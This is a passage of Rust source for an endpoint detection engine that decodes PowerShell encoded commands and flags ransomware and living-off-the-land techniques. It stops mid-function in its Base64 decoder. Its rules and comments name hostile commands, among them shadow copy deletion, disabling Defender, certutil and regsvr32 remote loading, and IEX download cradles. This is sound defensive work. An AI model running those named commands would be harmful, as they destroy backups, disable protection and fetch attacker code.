// SPDX-License-Identifier: MPL-2.0

//! Cross-platform process & command-line behavioral detection engine (FC-10).
//!
//! Pure-Rust, zero-`unsafe` evaluator that inspects newly spawned processes
//! (`ProcessSpawnEvent`) for fileless malware & Living-off-the-Land Binaries
//! (LOLBins) attack techniques:
//!
//! - Automatic UTF-16LE Base64 deobfuscation for PowerShell `-EncodedCommand`
//!   (and all valid PowerShell prefix abbreviations such as `-e`, `-ec`, `-en`,
//!   `-enc`, `-encoded`, with `-` or `/` prefixes and a hard 64 KiB input cap).
//! - Built-in zero-false-positive behavioral rules aligned with high-signal
//!   Sigma rules:
//!   - `BHV-001`: Shadow copy deletion & Windows recovery tampering
//!   - `BHV-002`: PowerShell in-memory download & execute (IEX cradle)
//!   - `BHV-003`: LOLBins remote payload loading (`mshta`, `certutil`, `regsvr32`, `rundll32`)
//!   - `BHV-004`: Abnormal Office / PDF parent-to-shell/LOLBin child process chain
//!   - `BHV-005`: Antivirus / Defender exclusion or real-time monitoring tampering

use s8guard_types::{DetectionSource, ScanVerdict, ThreatSeverity};
use serde::{Deserialize, Serialize};

/// Hard upper bound (64 KiB) for Base64 `-EncodedCommand` input decoding (Anti-DoS).
pub const MAX_ENCODED_COMMAND_B64_BYTES: usize = 64 * 1024;

/// Maximum UTF-8 byte length for a decoded command snippet embedded in IPC alerts
/// so alerts remain compact and well below the 1 MiB IPC frame limit.
pub const MAX_ALERT_DECODED_PREVIEW_BYTES: usize = 2048;

/// Maximum UTF-8 byte length for a formatted behavioral alert action summary.
pub const MAX_ALERT_SUMMARY_BYTES: usize = 4096;

/// Rule IDs exported as constants for consistent auditing and testing.
pub const RULE_BHV_001: &str = "BHV-001";
pub const RULE_BHV_002: &str = "BHV-002";
pub const RULE_BHV_003: &str = "BHV-003";
pub const RULE_BHV_004: &str = "BHV-004";
pub const RULE_BHV_005: &str = "BHV-005";

/// Cross-platform representation of a newly spawned process.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProcessSpawnEvent {
    /// OS process identifier of the spawned process.
    pub pid: u32,
    /// Parent process identifier.
    pub ppid: u32,
    /// Parent executable name (e.g. `WINWORD.EXE` or `explorer.exe`).
    pub parent_name: String,
    /// Full path (or executable name) of the spawned process image.
    pub image_path: String,
    /// Full command line passed to the process.
    pub command_line: String,
    /// Account / user string owning the process (e.g. `HOST\alice`).
    pub user: String,
}

/// Successfully decoded PowerShell `-EncodedCommand` payload.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DecodedCommand {
    /// The flag token observed on the command line (e.g. `-Enc`, `/EncodedCommand`).
    pub raw_flag: String,
    /// Full decoded UTF-8 plaintext script.
    pub decoded_text: String,
    /// Compact preview safe for IPC alert payloads.
    pub preview: String,
    /// `true` if `preview` was truncated from `decoded_text`.
    pub preview_truncated: bool,
}

/// A single behavioral rule hit.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BehaviorMatch {
    /// Stable rule identifier (`BHV-001` .. `BHV-005`).
    pub rule_id: String,
    /// Short human-readable rule title.
    pub rule_name: String,
    /// Canonical Studio0808 threat name.
    pub threat_name: String,
    /// Severity level (`High` or `Critical`).
    pub severity: ThreatSeverity,
    /// Human-readable explanation of why the rule matched.
    pub description: String,
    /// Concrete tokens/patterns that triggered the rule.
    pub matched_indicators: Vec<String>,
    /// Truncated decoded script preview if PowerShell deobfuscation contributed.
    pub decoded_command_preview: Option<String>,
}

/// Complete behavioral evaluation outcome for a [`ProcessSpawnEvent`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BehaviorEvaluation {
    /// Decoded PowerShell script, if a valid `-EncodedCommand` payload was present.
    pub decoded_command: Option<DecodedCommand>,
    /// All matching behavioral rules, sorted highest severity first then by rule ID.
    pub matches: Vec<BehaviorMatch>,
}

impl BehaviorEvaluation {
    /// Returns `true` if no behavioral rule matched.
    #[must_use]
    pub fn is_clean(&self) -> bool {
        self.matches.is_empty()
    }

    /// Returns the highest-severity match, if any.
    #[must_use]
    pub fn primary_match(&self) -> Option<&BehaviorMatch> {
        self.matches.first()
    }

    /// Returns the maximum severity across all matches, if any.
    #[must_use]
    pub fn max_severity(&self) -> Option<ThreatSeverity> {
        self.primary_match().map(|m| m.severity)
    }

    /// Returns `true` if any matched rule has [`ThreatSeverity::Critical`].
    #[must_use]
    pub fn has_critical(&self) -> bool {
        self.max_severity() == Some(ThreatSeverity::Critical)
    }

    /// Converts this evaluation into a canonical [`ScanVerdict`].
    #[must_use]
    pub fn to_scan_verdict(&self) -> ScanVerdict {
        match self.primary_match() {
            None => ScanVerdict::Clean,
            Some(hit) => ScanVerdict::Malicious {
                threat_name: hit.threat_name.clone(),
                severity: hit.severity,
                source: DetectionSource::BehavioralEtw,
            },
        }
    }
}

/// Known non-shell developer/compiler/search/editor executables whose own CLI
/// arguments (e.g. `git commit -m "fix vssadmin delete shadows"`) should not
/// trigger shell/LOLBin command-line rules.
///
/// Note: `BHV-004` (parent-child chain) is still evaluated unconditionally, and
/// if any of these tools spawns a malicious `powershell.exe` / `cmd.exe` child,
/// the child process itself IS evaluated and caught.
const BENIGN_DEV_TOOL_NAMES: &[&str] = &[
    "git.exe",
    "git",
    "cargo.exe",
    "cargo",
    "rustc.exe",
    "rustc",
    "rustdoc.exe",
    "rustdoc",
    "clippy-driver.exe",
    "rust-analyzer.exe",
    "rustfmt.exe",
    "rg.exe",
    "grep.exe",
    "findstr.exe",
    "code.exe",
    "devenv.exe",
    "msbuild.exe",
    "cl.exe",
    "clang.exe",
    "clang++.exe",
    "gcc.exe",
    "g++.exe",
    "link.exe",
    "lld.exe",
    "lld-link.exe",
    "node.exe",
    "npm.exe",
    "npx.exe",
    "yarn.exe",
    "pnpm.exe",
    "tsc.exe",
];

/// Office and PDF viewer parent executable names monitored by `BHV-004`.
const OFFICE_PDF_PARENTS: &[&str] = &[
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
    "msaccess.exe",
    "mspub.exe",
    "visio.exe",
    "eqnedt32.exe",
    "acrord32.exe",
    "acrobat.exe",
    "foxitpdfreader.exe",
    "foxitreader.exe",
];

/// High-risk shell / scripting / LOLBin children flagged when spawned by an
/// Office or PDF parent (`BHV-004`).
const SUSPICIOUS_OFFICE_CHILDREN: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

/// PowerShell executable basenames.
const POWERSHELL_NAMES: &[&str] = &[
    "powershell.exe",
    "powershell",
    "pwsh.exe",
    "pwsh",
    "powershell_ise.exe",
];

/// Evaluates a [`ProcessSpawnEvent`] against all built-in behavioral rules
/// (`BHV-001` .. `BHV-005`), automatically decoding any PowerShell UTF-16LE
/// Base64 `-EncodedCommand` payload first.
///
/// This function is pure, allocation-bounded, and guaranteed never to panic.
#[must_use]
pub fn evaluate_process_spawn(event: &ProcessSpawnEvent) -> BehaviorEvaluation {
    let image_name = extract_basename_lower(&event.image_path);
    let parent_name = extract_basename_lower(&event.parent_name);

    let mut matches = Vec::new();

    // BHV-004 checks parent-child process lineage regardless of command line.
    if let Some(m) = check_bhv_004(&parent_name, &image_name) {
        matches.push(m);
    }

    // Known non-shell developer/compiler tools are exempt from command-line
    // LOLBin string matching to prevent false positives on commit messages,
    // test filter strings, and code search queries.
    if is_benign_dev_tool(&image_name) {
        return BehaviorEvaluation {
            decoded_command: None,
            matches,
        };
    }

    let decoded_command = decode_powershell_encoded_command(&image_name, &event.command_line);
    let decoded_preview = decoded_command.as_ref().map(|d| d.preview.clone());

    let raw_lower = event.command_line.to_ascii_lowercase();
    let decoded_lower = decoded_command
        .as_ref()
        .map(|d| d.decoded_text.to_ascii_lowercase())
        .unwrap_or_default();

    // Strip PowerShell backtick (`) obfuscation on secondary views so patterns
    // like `I`E`X` or `Down`loadString` are normalized without affecting normal paths.
    let raw_deobf = strip_backticks(&raw_lower);
    let decoded_deobf = strip_backticks(&decoded_lower);

    let combined_lower = if decoded_lower.is_empty() {
        raw_lower.clone()
    } else {
        format!("{raw_lower}\n{decoded_lower}")
    };
    let combined_deobf = if decoded_deobf.is_empty() {
        raw_deobf.clone()
    } else {
        format!("{raw_deobf}\n{decoded_deobf}")
    };

    let ctx = EvalContext {
        image_name: &image_name,
        raw_lower: &raw_lower,
        decoded_lower: &decoded_lower,
        combined_lower: &combined_lower,
        combined_deobf: &combined_deobf,
        has_decoded_payload: decoded_command.is_some(),
        decoded_preview: decoded_preview.as_deref(),
    };

    if let Some(m) = check_bhv_001(&ctx) {
        matches.push(m);
    }
    if let Some(m) = check_bhv_002(&ctx) {
        matches.push(m);
    }
    if let Some(m) = check_bhv_003(&ctx) {
        matches.push(m);
    }
    if let Some(m) = check_bhv_005(&ctx) {
        matches.push(m);
    }

    // Sort highest severity first, then deterministic rule ID order.
    matches.sort_by(|a, b| {
        severity_rank(b.severity)
            .cmp(&severity_rank(a.severity))
            .then_with(|| a.rule_id.cmp(&b.rule_id))
    });

    BehaviorEvaluation {
        decoded_command,
        matches,
    }
}

/// Convenience wrapper returning a canonical [`ScanVerdict`] directly.
#[must_use]
pub fn evaluate_to_scan_verdict(event: &ProcessSpawnEvent) -> ScanVerdict {
    evaluate_process_spawn(event).to_scan_verdict()
}

/// Formats a compact, IPC-safe alert summary string for [`BehaviorEvaluation`],
/// guaranteeing the result never exceeds `max_bytes` UTF-8 bytes.
#[must_use]
pub fn format_alert_summary(
    action_prefix: &str,
    event: &ProcessSpawnEvent,
    eval: &BehaviorEvaluation,
    max_bytes: usize,
) -> String {
    let Some(hit) = eval.primary_match() else {
        return truncate_utf8_safe(action_prefix, max_bytes);
    };

    let rule_ids: Vec<&str> = eval.matches.iter().map(|m| m.rule_id.as_str()).collect();
    let image_name = extract_basename_raw(&event.image_path);
    let mut text = format!(
        "{action_prefix} [{}] {} ({:?}) proc={} pid={} ppid={} parent={}",
        rule_ids.join(","),
        hit.threat_name,
        hit.severity,
        image_name,
        event.pid,
        event.ppid,
        extract_basename_raw(&event.parent_name),
    );
    if !event.user.is_empty() {
        text.push_str(" user=");
        text.push_str(&event.user);
    }
    text.push_str(" | ");
    text.push_str(&hit.description);

    if let Some(decoded) = &eval.decoded_command {
        text.push_str(" | decoded=");
        text.push_str(&sanitize_single_line(&decoded.preview));
    } else if !event.command_line.is_empty() {
        text.push_str(" | cmd=");
        text.push_str(&sanitize_single_line(&truncate_utf8_safe(
            &event.command_line,
            512,
        )));
    }

    truncate_utf8_safe(&text, max_bytes)
}

/// Safely truncates `text` to at most `max_bytes` UTF-8 bytes on a valid
/// character boundary, appending `"..."` when truncated and space allows.
#[must_use]
pub fn truncate_utf8_safe(text: &str, max_bytes: usize) -> String {
    if text.len() <= max_bytes {
        return text.to_string();
    }
    if max_bytes == 0 {
        return String::new();
    }
    const ELLIPSIS: &str = "...";
    if max_bytes <= ELLIPSIS.len() {
        let mut end = max_bytes;
        while end > 0 && !text.is_char_boundary(end) {
            end -= 1;
        }
        return text[..end].to_string();
    }
    let mut end = max_bytes - ELLIPSIS.len();
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    let mut out = String::with_capacity(end + ELLIPSIS.len());
    out.push_str(&text[..end]);
    out.push_str(ELLIPSIS);
    out
}

/// Detects and safely decodes a PowerShell UTF-16LE Base64 `-EncodedCommand`
/// argument from `command_line`.
///
/// Accepts `-` or `/` flag prefixes (plus Unicode dashes used for evasion) and
/// any legal PowerShell abbreviation (`-e`, `-ec`, `-en`, `-enc`, `-encoded`,
/// `-encodedcommand`, etc., case-insensitive), including inline `:` or `=`
/// value syntax (`-enc:JAB...`).
///
/// Enforces [`MAX_ENCODED_COMMAND_B64_BYTES`] (64 KiB) and returns `None`
/// gracefully on oversized input, invalid Base64, odd byte counts, or invalid
/// UTF-16LE sequences.
#[must_use]
pub fn decode_powershell_encoded_command(
    image_path_or_name: &str,
    command_line: &str,
) -> Option<DecodedCommand> {
    let image_lower = extract_basename_lower(image_path_or_name);
    let tokens = tokenize_command_line(command_line);
    if tokens.is_empty() {
        return None;
    }

    let is_ps_context = is_powershell_image(&image_lower)
        || tokens
            .first()
            .is_some_and(|t| is_powershell_image(&extract_basename_lower(t)))
        || has_powershell_style_flags(&tokens);

    let mut idx = 0usize;
    while idx < tokens.len() {
        let tok = &tokens[idx];
        if let Some((flag_part, inline_val)) = split_encoded_command_flag(tok, is_ps_context) {
            let candidate = match inline_val {
                Some(v) if !v.is_empty() => Some(v),
                _ => tokens.get(idx + 1).map(String::as_str),
            };
            if let Some(b64_arg) = candidate {
                if let Some(decoded_text) = decode_utf16le_base64(b64_arg) {
                    let preview =
                        truncate_utf8_safe(&decoded_text, MAX_ALERT_DECODED_PREVIEW_BYTES);
                    let preview_truncated = preview.len() < decoded_text.len()
                        || decoded_text.len() > MAX_ALERT_DECODED_PREVIEW_BYTES;
                    return Some(DecodedCommand {
                        raw_flag: flag_part.to_string(),
                        decoded_text,
                        preview,
                        preview_truncated,
                    });
                }
            }
        }
        idx += 1;
    }

    None
}

/// Decodes a UTF-16LE Base64 string up to [`MAX_ENCODED_COMMAND_B64_BYTES`]
/// (64 KiB). Returns `None` gracefully on oversized, malformed, odd-length, or
/// non-UTF-16LE input without ever panicking.
#[must_use]
pub fn decode_utf16le_base64(input: &str) -> Option<String> {
    let trimmed = input.trim().trim_matches(|c| c == '"' || c == '\'');
    if trimmed.is_empty() || trimmed.len() > MAX_ENCODED_COMMAND_B64_BYTES {
        return None;
    }

    let raw_bytes = decode_base64_strict(trimmed)?;
    if raw_bytes.len() < 2 || !raw_bytes.len().is_multiple_of(2) {
        return None;
    }

    let mut units = Vec::with_capacity(raw_bytes.len() / 2);
    for &pair in raw_bytes.as_chunks::<2>().0 {
        units.push(u16::from_le_bytes(pair));
    }

    let mut text = String::from_utf16(&units).ok()?;
    // Strip optional UTF-16 BOM and trailing NUL padding.
    if let Some(stripped) = text.strip_prefix('\u{FEFF}') {
        text = stripped.to_string();
    }
    while text.ends_with('\0') {
        text.pop();
    }

    // Reject payloads that contain only NULs/whitespace or are predominantly
    // non-printable garbage (guards against accidental Base64-like tokens).
    if text.trim().is_empty() {
        return None;
    }
    let total_chars = text.chars().count();
    let printable_chars = text
        .chars()
        .filter(|c| !c.is_control() || matches!(c, '\t' | '\n' | '\r'))
        .count();
    if total_chars == 0 || printable_chars * 10 < total_chars * 8 {
        return None;
    }

    Some(text)
}

// ---------------------------------------------------------------------------
// Internal rule implementations
// ---------------------------------------------------------------------------

struct EvalContext<'a> {
    image_name: &'a str,
    raw_lower: &'a str,
    decoded_lower: &'a str,
    combined_lower: &'a str,
    combined_deobf: &'a str,
    has_decoded_payload: bool,
    decoded_preview: Option<&'a str>,
}

fn check_bhv_001(ctx: &EvalContext<'_>) -> Option<BehaviorMatch> {
    let mut indicators = Vec::new();
    let text = ctx.combined_deobf;

    // 1. vssadmin delete shadows
    let is_vssadmin = ctx.image_name == "vssadmin.exe"
        || ctx.image_name == "vssadmin"
        || contains_word(text, "vssadmin")
        || contains_word(text, "vssadmin.exe");
    if is_vssadmin && contains_word(text, "delete") && contains_word(text, "shadows") {
        indicators.push("vssadmin delete shadows".to_string());
    }

    // 2. wmic shadowcopy delete
    let is_wmic = ctx.image_name == "wmic.exe"
        || ctx.image_name == "wmic"
        || contains_word(text, "wmic")
        || contains_word(text, "wmic.exe");
    if is_wmic && contains_word(text, "shadowcopy") && contains_word(text, "delete") {
        indicators.push("wmic shadowcopy delete".to_string());
    }

    // 3. bcdedit /set {default} recoveryenabled no  (or bootstatuspolicy ignoreallfailures)
    let is_bcdedit = ctx.image_name == "bcdedit.exe"
        || ctx.image_name == "bcdedit"
        || contains_word(text, "bcdedit")
        || contains_word(text, "bcdedit.exe");
    if is_bcdedit && contains_word(text, "recoveryenabled") && contains_word(text, "no") {
        indicators.push("bcdedit recoveryenabled no".to_string());
    }
    if is_bcdedit
        && contains_word(text, "bootstatuspolicy")
        && contains_word(text, "ignoreallfailures")
    {
        indicators.push("bcdedit bootstatuspolicy ignoreallfailures".to_string());
    }

    // 4. wbadmin delete catalog / systemstatebackup
    let is_wbadmin = ctx.image_name == "wbadmin.exe"
        || ctx.image_name == "wbadmin"
        || contains_word(text, "wbadmin")
        || contains_word(text, "wbadmin.exe");
    if is_wbadmin
        && contains_word(text, "delete")
        && (contains_word(text, "catalog") || contains_word(text, "systemstatebackup"))
    {
        indicators.push("wbadmin delete backup/catalog".to_string());
    }

    // 5. PowerShell WMI/CIM Win32_ShadowCopy deletion
    if contains_word(text, "win32_shadowcopy")
        && (contains_word(text, "delete") || contains_word(text, "remove-ciminstance"))
    {
        indicators.push("win32_shadowcopy delete".to_string());
    }

    if indicators.is_empty() {
        return None;
    }

    Some(BehaviorMatch {
        rule_id: RULE_BHV_001.to_string(),
        rule_name: "Shadow Copy Deletion & Recovery Tampering".to_string(),
        threat_name: "Behavior.Ransomware.ShadowCopyDeletion".to_string(),
        severity: ThreatSeverity::Critical,
        description: format!(
            "Detected ransomware-style shadow copy deletion or recovery tampering ({})",
            indicators.join(", ")
        ),
        matched_indicators: indicators,
        decoded_command_preview: ctx.decoded_preview.map(ToOwned::to_owned),
    })
}

fn check_bhv_002(ctx: &EvalContext<'_>) -> Option<BehaviorMatch> {
    let text = ctx.combined_deobf;

    let mut exec_hits = Vec::new();
    if contains_word(text, "iex") {
        exec_hits.push("IEX");
    }
    if contains_word(text, "invoke-expression") {
        exec_hits.push("Invoke-Expression");
    }
    if text.contains("scriptblock]::create") {
        exec_hits.push("[ScriptBlock]::Create");
    }
    if exec_hits.is_empty() {
        return None;
    }

    let mut delivery_hits = Vec::new();
    let mut high_confidence_delivery = false;

    if text.contains("net.webclient") {
        delivery_hits.push("Net.WebClient");
        high_confidence_delivery = true;
    }
    if contains_word(text, "downloadstring") {
        delivery_hits.push("DownloadString");
        high_confidence_delivery = true;
    }
    if contains_word(text, "downloaddata") {
        delivery_hits.push("DownloadData");
        high_confidence_delivery = true;
    }
    if contains_word(text, "downloadfile") {
        delivery_hits.push("DownloadFile");
        high_confidence_delivery = true;
    }
    if contains_word(text, "frombase64string") {
        delivery_hits.push("FromBase64String");
        high_confidence_delivery = true;
    }
    if text.contains("deflatestream") || text.contains("gzipstream") {
        delivery_hits.push("CompressionStream");
        high_confidence_delivery = true;
    }
    if (contains_word(text, "invoke-webrequest")
        || contains_word(text, "iwr")
        || contains_word(text, "invoke-restmethod")
        || contains_word(text, "irm"))
        && (text.contains("http://") || text.contains("https://"))
    {
        delivery_hits.push("WebRequest(URL)");
    }

    if delivery_hits.is_empty() {
        return None;
    }

    let mut evasion_hits = Vec::new();
    if has_hidden_window_flag(ctx.raw_lower) || has_hidden_window_flag(ctx.decoded_lower) {
        evasion_hits.push("WindowStyle Hidden");
    }
    if has_bypass_policy_flag(ctx.raw_lower) || has_bypass_policy_flag(ctx.decoded_lower) {
        evasion_hits.push("ExecutionPolicy Bypass");
    }
    if ctx.has_decoded_payload {
        evasion_hits.push("EncodedCommand");
    }

    // Require either evasion/encoding OR unmistakable Net.WebClient/DownloadString/FromBase64String cradle.
    if evasion_hits.is_empty() && !high_confidence_delivery {
        return None;
    }

    let severity = if !evasion_hits.is_empty() {
        ThreatSeverity::Critical
    } else {
        ThreatSeverity::High
    };

    let mut indicators: Vec<String> = exec_hits.into_iter().map(ToOwned::to_owned).collect();
    indicators.extend(delivery_hits.into_iter().map(ToOwned::to_owned));
    indicators.extend(evasion_hits.into_iter().map(ToOwned::to_owned));

    Some(BehaviorMatch {
        rule_id: RULE_BHV_002.to_string(),
        rule_name: "PowerShell In-Memory Download & Execute (IEX Cradle)".to_string(),
        threat_name: "Behavior.PowerShell.MemoryDownloadExec".to_string(),
        severity,
        description: format!(
            "Detected PowerShell memory download-and-execute cradle ({})",
            indicators.join(" + ")
        ),
        matched_indicators: indicators,
        decoded_command_preview: ctx.decoded_preview.map(ToOwned::to_owned),
    })
}

fn check_bhv_003(ctx: &EvalContext<'_>) -> Option<BehaviorMatch> {
    let text = ctx.combined_lower;
    let has_http = text.contains("http://") || text.contains("https://");
    let has_script_uri = text.contains("javascript:") || text.contains("vbscript:");

    let mut indicators = Vec::new();
    let mut critical = false;

    // 1. mshta http://... | https://... | javascript:... | vbscript:...
    let is_mshta = ctx.image_name == "mshta.exe"
        || ctx.image_name == "mshta"
        || contains_word(text, "mshta")
        || contains_word(text, "mshta.exe");
    if is_mshta && (has_http || has_script_uri) {
        indicators.push("mshta remote/script payload".to_string());
        critical = true;
    }

    // 2. certutil -urlcache ... http://... / https://... / ftp://...
    let is_certutil = ctx.image_name == "certutil.exe"
        || ctx.image_name == "certutil"
        || contains_word(text, "certutil")
        || contains_word(text, "certutil.exe");
    let has_urlcache = has_flag_token(text, "urlcache");
    if is_certutil && has_urlcache && (has_http || text.contains("ftp://")) {
        indicators.push("certutil -urlcache remote download".to_string());
        critical = true;
    }

    // 3. regsvr32 ... /i:http... scrobj.dll (Squiblydoo)
    let is_regsvr32 = ctx.image_name == "regsvr32.exe"
        || ctx.image_name == "regsvr32"
        || contains_word(text, "regsvr32")
        || contains_word(text, "regsvr32.exe");
    if is_regsvr32 && contains_word(text, "scrobj.dll") && has_http {
        indicators.push("regsvr32 remote scrobj.dll scriptlet".to_string());
        critical = true;
    }

    // 4. rundll32 javascript:/vbscript:
    let is_rundll32 = ctx.image_name == "rundll32.exe"
        || ctx.image_name == "rundll32"
        || contains_word(text, "rundll32")
        || contains_word(text, "rundll32.exe");
    if is_rundll32 && has_script_uri {
        indicators.push("rundll32 script URI proxy execution".to_string());
        critical = true;
    }

    if indicators.is_empty() {
        return None;
    }

    Some(BehaviorMatch {
        rule_id: RULE_BHV_003.to_string(),
        rule_name: "LOLBins Remote Payload Loading".to_string(),
        threat_name: "Behavior.LOLBin.RemotePayloadLoad".to_string(),
        severity: if critical {
            ThreatSeverity::Critical
        } else {
            ThreatSeverity::High
        },
        description: format!(
            "Detected Living-off-the-Land binary loading remote/script payload ({})",
            indicators.join(", ")
        ),
        matched_indicators: indicators,
        decoded_command_preview: ctx.decoded_preview.map(ToOwned::to_owned),
    })
}

fn check_bhv_004(parent_name: &str, child_name: &str) -> Option<BehaviorMatch> {
    if parent_name.is_empty() || child_name.is_empty() {
        return None;
    }
    if !OFFICE_PDF_PARENTS.contains(&parent_name) {
        return None;
    }
    if !SUSPICIOUS_OFFICE_CHILDREN.contains(&child_name) {
        return None;
    }

    Some(BehaviorMatch {
        rule_id: RULE_BHV_004.to_string(),
        rule_name: "Suspicious Office / PDF Child Process Chain".to_string(),
        threat_name: "Behavior.Exploit.OfficePdfShellSpawn".to_string(),
        severity: ThreatSeverity::Critical,
        description: format!(
            "Document application '{parent_name}' spawned high-risk shell/LOLBin '{child_name}'"
        ),
        matched_indicators: vec![format!("{parent_name} -> {child_name}")],
        decoded_command_preview: None,
    })
}

fn check_bhv_005(ctx: &EvalContext<'_>) -> Option<BehaviorMatch> {
    let text = ctx.combined_deobf;
    let mut indicators = Vec::new();
    let mut disables_protection = false;

    // 1. Add-MpPreference -ExclusionPath / -ExclusionProcess / -ExclusionExtension / -ExclusionIpAddress
    if contains_word(text, "add-mppreference") {
        for flag in [
            "exclusionpath",
            "exclusionprocess",
            "exclusionextension",
            "exclusionipaddress",
        ] {
            if has_flag_token(text, flag) {
                indicators.push(format!("Add-MpPreference -{flag}"));
            }
        }
    }

    // 2. Set-MpPreference -DisableRealtimeMonitoring / -DisableBehaviorMonitoring / etc.
    // Ignore explicit re-enabling commands (`$false` / `0`).
    if contains_word(text, "set-mppreference") {
        for flag in [
            "disablerealtimemonitoring",
            "disablebehaviormonitoring",
            "disableioavprotection",
            "disablescriptscanning",
            "disableintrusionpreventionsystem",
        ] {
            if has_flag_not_false(text, flag) {
                indicators.push(format!("Set-MpPreference -{flag}"));
                disables_protection = true;
            }
        }
    }

    // 3. MpCmdRun.exe -RemoveDefinitions -All
    let is_mpcmdrun = ctx.image_name == "mpcmdrun.exe" || contains_word(text, "mpcmdrun");
    if is_mpcmdrun && has_flag_token(text, "removedefinitions") && has_flag_token(text, "all") {
        indicators.push("MpCmdRun -RemoveDefinitions -All".to_string());
        disables_protection = true;
    }

    if indicators.is_empty() {
        return None;
    }

    let stealthy = ctx.has_decoded_payload
        || has_hidden_window_flag(ctx.raw_lower)
        || has_hidden_window_flag(ctx.decoded_lower);
    let severity = if stealthy && disables_protection {
        ThreatSeverity::Critical
    } else {
        ThreatSeverity::High
    };

    Some(BehaviorMatch {
        rule_id: RULE_BHV_005.to_string(),
        rule_name: "Antivirus / Defender Tampering or Exclusion Abuse".to_string(),
        threat_name: "Behavior.DefenseEvasion.AvTampering".to_string(),
        severity,
        description: format!(
            "Detected attempt to weaken or exclude paths from Windows Defender ({})",
            indicators.join(", ")
        ),
        matched_indicators: indicators,
        decoded_command_preview: ctx.decoded_preview.map(ToOwned::to_owned),
    })
}

// ---------------------------------------------------------------------------
// Parsing, Base64, and normalization helpers
// ---------------------------------------------------------------------------

fn severity_rank(s: ThreatSeverity) -> u8 {
    match s {
        ThreatSeverity::Low => 1,
        ThreatSeverity::Medium => 2,
        ThreatSeverity::High => 3,
        ThreatSeverity::Critical => 4,
    }
}

fn extract_basename_raw(path: &str) -> &str {
    let trimmed = path.trim().trim_matches('"');
    trimmed
        .rsplit(['\\', '/'])
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or(trimmed)
}

fn extract_basename_lower(path: &str) -> String {
    extract_basename_raw(path).to_ascii_lowercase()
}

fn is_benign_dev_tool(image_lower: &str) -> bool {
    BENIGN_DEV_TOOL_NAMES.contains(&image_lower)
}

fn is_powershell_image(image_lower: &str) -> bool {
    POWERSHELL_NAMES.contains(&image_lower)
}

fn strip_backticks(s: &str) -> String {
    if !s.contains('`') {
        return s.to_string();
    }
    s.chars().filter(|&c| c != '`').collect()
}

fn sanitize_single_line(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            '\r' | '\n' | '\t' => ' ',
            other if other.is_control() => ' ',
            other => other,
        })
        .collect()
}

/// Tokenizes a Windows command line respecting `'...'` and `"..."` quoting.
fn tokenize_command_line(cmdline: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;

    for ch in cmdline.chars() {
        match quote {
            Some(q) => {
                if ch == q {
                    quote = None;
                } else {
                    current.push(ch);
                }
            }
            None => match ch {
                '"' | '\'' => {
                    quote = Some(ch);
                }
                c if c.is_whitespace() => {
                    if !current.is_empty() {
                        tokens.push(std::mem::take(&mut current));
                    }
                }
                c => current.push(c),
            },
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn has_powershell_style_flags(tokens: &[String]) -> bool {
    tokens.iter().any(|tok| {
        let Some(rest) = strip_flag_prefix(tok) else {
            return false;
        };
        let lower = rest
            .split([':', '='])
            .next()
            .unwrap_or_default()
            .to_ascii_lowercase();
        matches!(
            lower.as_str(),
            "nop"
                | "noprofile"
                | "noninteractive"
                | "noni"
                | "windowstyle"
                | "ep"
                | "executionpolicy"
                | "encodedcommand"
                | "enc"
        )
    })
}

fn strip_flag_prefix(token: &str) -> Option<&str> {
    let first = token.chars().next()?;
    if matches!(first, '-' | '/' | '\u{2013}' | '\u{2014}' | '\u{2015}') {
        Some(&token[first.len_utf8()..])
    } else {
        None
    }
}

/// Checks whether `token` is a PowerShell `-EncodedCommand` flag (or valid
/// prefix abbreviation). Returns `Some((flag_part, optional_inline_value))`.
fn split_encoded_command_flag(token: &str, is_ps_context: bool) -> Option<(&str, Option<&str>)> {
    let rest = strip_flag_prefix(token)?;
    let (flag_name, inline_val) = match rest.find([':', '=']) {
        Some(pos) => (&rest[..pos], Some(&rest[pos + 1..])),
        None => (rest, None),
    };
    let lower = flag_name.to_ascii_lowercase();
    if lower.is_empty() {
        return None;
    }

    // Single-letter `-e` is accepted by PowerShell, so only treat it as
    // `-EncodedCommand` when PowerShell context is established (avoids
    // touching `node -e` / `git -e`).
    if lower == "e" {
        if !is_ps_context {
            return None;
        }
        let flag_slice = match token.find([':', '=']) {
            Some(pos) => &token[..pos],
            None => token,
        };
        return Some((flag_slice, inline_val));
    }

    // PowerShell also accepts `-ec` and any prefix of `encodedcommand` >= 2 chars
    // (`-en`, `-enc`, `-enco`, ..., `-encodedcommand`).
    if lower == "ec" || (lower.len() >= 2 && "encodedcommand".starts_with(&lower)) {
        let flag_slice = match token.find([':', '=']) {
            Some(pos) => &token[..pos],
            None => token,
        };
        return Some((flag_slice, inline_val));
    }

    None
}

/// Pure-Rust standard/URL-safe Base64 decoder (zero external crate, zero panic).
fn decode_base64_strict(input: &str) -> Option<Vec<u8>> {
    // Filter ASCII whitespace that may appear inside wrapped quoted arguments.
    let mut clean: Vec<u8> = Vec::with_capacity(input.len());
    for &b in input.as_bytes() {
        if b.is_ascii_whitespace() {
            continue;
        }
        clean.push(b);
    }
    if clean.is_empty() {
        return None;
    }
    // Accept missing trailing '=' padding if length mod 4 is 2 or 3; reject mod 4 == 1.
    let rem = clean.len() % 4;
    if rem == 1 {
        return None;
    }
    if rem == 2 {
        clean.push(b'=');
        clean.push(b'=');
    } else if rem == 3 {
        clean.push(b'=');
    }

    let mut out = Vec::with_capacity((clean.len() / 4) * 3);
    let total_chunks = clean.len() / 4;

    for (chunk_idx, chunk) in clean.as_chunks::<4>().0.iter().enumerate() {
        let is_last = chunk_idx + 1 == total_chunks;
        let a = decode_b64_char(chunk[0])?;
        let b = decode_b64_char(chunk[1])?;

        match (chunk[2], chunk[3]) {
            (b'=', b'=') => {
